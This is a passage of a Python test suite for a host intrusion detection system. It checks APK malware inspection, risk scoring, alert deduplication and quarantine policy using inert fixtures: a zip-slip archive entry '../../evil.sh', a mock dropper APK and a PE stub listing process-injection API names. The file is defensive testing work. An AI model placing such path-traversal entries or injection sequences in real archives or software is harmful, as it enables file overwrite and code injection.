        apk_file = os.path.join(self.temp_dir, "dropper.apk")
        with open(apk_file, "wb") as f:
            f.write(apk_bytes)

        result = self.inspector.inspect(apk_file)
        self.assertTrue(len(result["embedded_threats"]) >= 2)
        self.assertTrue(any("payload.exe" in p for p in result["embedded_threats"]))
        self.assertTrue(any("rootkit.sh" in p for p in result["embedded_threats"]))
        self.assertTrue(any("root" in rf.lower() or "su" in rf.lower() for rf in result["risk_factors"]))
        self.assertTrue(result["risk_score"] >= 70)

    def test_zip_slip_path_traversal_safe_rejection(self):
        """Archive entries with directory traversal (../..) must be flagged and safely rejected."""
        apk_bytes = create_minimal_apk_bytes(
            extra_files={
                "../../evil.sh": b"echo evil",
            }
        )
        apk_file = os.path.join(self.temp_dir, "zip_slip.apk")
        with open(apk_file, "wb") as f:
            f.write(apk_bytes)

        result = self.inspector.inspect(apk_file)
        self.assertTrue(any("path traversal" in rf.lower() for rf in result["risk_factors"]))
        self.assertTrue(result["risk_score"] >= 70)

    def test_resource_limits_oversized_file(self):
        """Files exceeding MAX_APK_FILE_SIZE abort gracefully with data_availability status."""
        tiny_inspector = BoundedAPKInspector(max_file_size=100)  # 100 bytes limit
        apk_bytes = create_minimal_apk_bytes()
        apk_file = os.path.join(self.temp_dir, "large.apk")
        with open(apk_file, "wb") as f:
            f.write(apk_bytes)

        result = tiny_inspector.inspect(apk_file)
        self.assertTrue(result["is_apk"])
        self.assertIn("EXCEEDS_SIZE_LIMIT", result["data_availability"]["apk_archive"])

    def test_corrupt_malformed_archive_handling(self):
        """Malformed/corrupt archives do not raise unhandled exceptions."""
        corrupt_file = os.path.join(self.temp_dir, "corrupt.apk")
        with open(corrupt_file, "wb") as f:
            f.write(b"PK\x03\x04corrupted_header_data_garbage")

        result = self.inspector.inspect(corrupt_file)
        self.assertIn("UNAVAILABLE:BAD_ZIP_FILE", result["data_availability"]["apk_archive"])

    def test_apk_v2_signing_and_cert_extraction(self):
        """Parse static X.509 cert metadata and identify APK Signing Block Scheme v2 without penalty."""
        # 1. APK with X.509 certificate in v1 (META-INF)
        apk_v1_bytes = create_minimal_apk_bytes(include_v1_cert=True, include_v2_block=False)
        apk_v1_file = os.path.join(self.temp_dir, "app_v1.apk")
        with open(apk_v1_file, "wb") as f:
            f.write(apk_v1_bytes)

        res_v1 = self.inspector.inspect(apk_v1_file)
        self.assertTrue(res_v1["is_apk"])
        self.assertIn("v1", res_v1["signature_schemes"])
        self.assertEqual(res_v1["data_availability"]["signing_cert"], "AVAILABLE")
        self.assertTrue(len(res_v1["certificates"]) > 0)
        cert_entry = res_v1["certificates"][0]
        self.assertTrue(len(cert_entry.get("x509_certificates", [])) > 0)
        x509_info = cert_entry["x509_certificates"][0]
        self.assertEqual(x509_info["parse_status"], "PARSED_OK")
        self.assertIn("Android Test Signer", x509_info["subject"])
        self.assertTrue(x509_info["is_self_signed"])
        self.assertEqual(len(x509_info["fingerprint_sha256"]), 64)

        # 2. Modern APK with Scheme v2 Signing Block only (no v1 JAR cert)
        apk_v2_bytes = create_minimal_apk_bytes(include_v1_cert=False, include_v2_block=True)
        apk_v2_file = os.path.join(self.temp_dir, "app_v2_only.apk")
        with open(apk_v2_file, "wb") as f:
            f.write(apk_v2_bytes)

        res_v2 = self.inspector.inspect(apk_v2_file)
        self.assertTrue(res_v2["is_apk"])
        self.assertIn("v2", res_v2["signature_schemes"])
        self.assertEqual(res_v2["data_availability"]["signing_cert"], "AVAILABLE")
        # Must NOT be penalized as missing certificate
        self.assertFalse(any("missing signing certificate" in rf for rf in res_v2["risk_factors"]))


class TestScoringCorroborationAndDeduplication(unittest.TestCase):
    """Verify threat scoring determinism, multi-source corroboration, and alert deduplication."""

    def test_identical_evidence_deterministic_score(self):
        """Identical inputs must produce strictly identical risk scores, severities, and confidence."""
        rules = [{"severity": "High", "confidence": 0.85}]
        score1, sev1, conf1 = ThreatScorer.calculate_score_and_severity(matched_rules=rules)
        score2, sev2, conf2 = ThreatScorer.calculate_score_and_severity(matched_rules=rules)
        self.assertEqual((score1, sev1, conf1), (score2, sev2, conf2))

    def test_single_weak_indicator_remains_low_severity(self):
        """A single weak indicator must never escalate into High or Critical severity."""
        score, sev, conf = ThreatScorer.calculate_score_and_severity(custom_markers=["suspicious script string"])
        self.assertIn(sev, ["Low", "Informational"])
        self.assertTrue(score < 30)
        self.assertTrue(conf <= 0.6)

    def test_multi_source_corroboration_escalates_score_and_confidence(self):
        """Combining independent sources (YARA + APK risk + custom indicator) systematically escalates."""
        single_yara = [{"severity": "High", "confidence": 0.80}]
        score_single, sev_single, conf_single = ThreatScorer.calculate_score_and_severity(matched_rules=single_yara)

        # Corroborate with APK high-risk combo
        apk_data = {"is_apk": True, "risk_score": 75, "confidence": 0.85}
        score_corroborated, sev_corroborated, conf_corroborated = ThreatScorer.calculate_score_and_severity(
            matched_rules=single_yara,
            apk_info=apk_data,
            custom_markers=["c2 beacon string"],
        )
        self.assertTrue(score_corroborated > score_single)
        self.assertTrue(conf_corroborated > conf_single)
        self.assertEqual(sev_corroborated, "Critical")

    def test_alert_deduplication_aggregates_encounters(self):
        """Repeat scans of identical file hash increment encounter count and merge evidence without duplication."""
        dedup = AlertDeduplicator()
        finding1 = Finding(
            source="file",
            message="Suspicious test file detected",
            severity="High",
            confidence=0.85,
            evidence={"sha256": "abcdef123456", "path": "C:\\test\\a.ps1"},
        )
        is_new1, res1 = dedup.process(finding1, file_hash="abcdef123456")
        self.assertTrue(is_new1)
        self.assertEqual(res1.evidence["encounter_count"], 1)

        finding2 = Finding(
            source="file",
            message="Suspicious test file detected again",
            severity="High",
            confidence=0.85,
            evidence={"sha256": "abcdef123456", "path": "C:\\test\\a.ps1", "new_marker": "added_intel"},
        )
        is_new2, res2 = dedup.process(finding2, file_hash="abcdef123456")
        self.assertFalse(is_new2)
        self.assertEqual(res2.evidence["encounter_count"], 2)
        self.assertIn("new_marker", res2.evidence)

        summary = dedup.get_summary()
        self.assertEqual(summary["unique_tracked_targets"], 1)
        self.assertEqual(summary["total_encounters"], 2)


class TestEndToEndPipelinePhase2(unittest.TestCase):
    """End-to-end integration tests for APK inspection and quarantine response in HIDS pipeline."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.test_area = os.path.join(self.temp_dir, "test_area")
        self.test_quarantine = os.path.join(self.temp_dir, "test_quarantine")
        os.makedirs(self.test_area, exist_ok=True)
        os.makedirs(self.test_quarantine, exist_ok=True)

        self.hids = HIDS()
        # Direct quarantine directory to temp
        self.hids.quarantine_dir = self.test_quarantine
        self.hids.config.set("PATHS", "quarantine_dir", self.test_quarantine)

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_pipeline_renamed_apk_with_dangerous_permissions_detected(self):
        """Pipeline detects renamed APK (.bin) with dangerous permissions, attaches evidence and ledger entry."""
        apk_bytes = create_minimal_apk_bytes(
            package_name="com.stealth.spyware",
            permissions=[
                "android.permission.RECEIVE_SMS",
                "android.permission.SEND_SMS",
                "android.permission.SYSTEM_ALERT_WINDOW",
            ],
            extra_files={"assets/dropper.exe": b"MZ\x90payload"},
        )
        test_file = os.path.join(self.test_area, "sample_update.bin")
        with open(test_file, "wb") as f:
            f.write(apk_bytes)

        matches = self.hids.analyze_file(test_file, "created")
        self.assertTrue(len(self.hids.suspicious_activities) > 0)
        latest: Finding = self.hids.suspicious_activities[-1]

        # Verify finding details
        self.assertEqual(latest.source, "file")
        self.assertIn(latest.severity, ["High", "Critical"])
        self.assertIn("apk", latest.evidence)
        apk_evidence = latest.evidence["apk"]
        self.assertEqual(apk_evidence["package_name"], "com.stealth.spyware")
        self.assertEqual(latest.data_availability["apk_archive"], "AVAILABLE")

        # Verify ledger recorded the finding
        is_valid, errors = self.hids.audit_ledger.verify_integrity()
        self.assertTrue(is_valid, f"Ledger verification failed: {errors}")

    def test_quarantine_config_cannot_bypass_response_policy(self):
        """A config flag cannot override an explicit policy decision to keep a file alert-only."""
        policy_section = "RESPONSE"
        if not self.hids.config.has_section(policy_section):
            self.hids.config.add_section(policy_section)
        self.hids.config.set(policy_section, "quarantine", "true")
        self.hids.response_policy.allow_quarantine = False
        sample_path = os.path.join(self.test_area, "inert_injection_fixture.exe")
        with open(sample_path, "wb") as sample:
            sample.write(b"MZ\x90\x00" + b"\x00" * 80 + b"VirtualAlloc WriteProcessMemory CreateRemoteThread")

        matches = self.hids.analyze_file(sample_path, "created")
        self.assertTrue(any(m.rule == "RULE_PE_PROCESS_INJECTION_LOADER_01" for m in matches))
        self.assertTrue(os.path.exists(sample_path), "Policy-disabled quarantine must leave the file in place")
        self.assertEqual(os.listdir(self.test_quarantine), [])


if __name__ == "__main__":
    unittest.main()
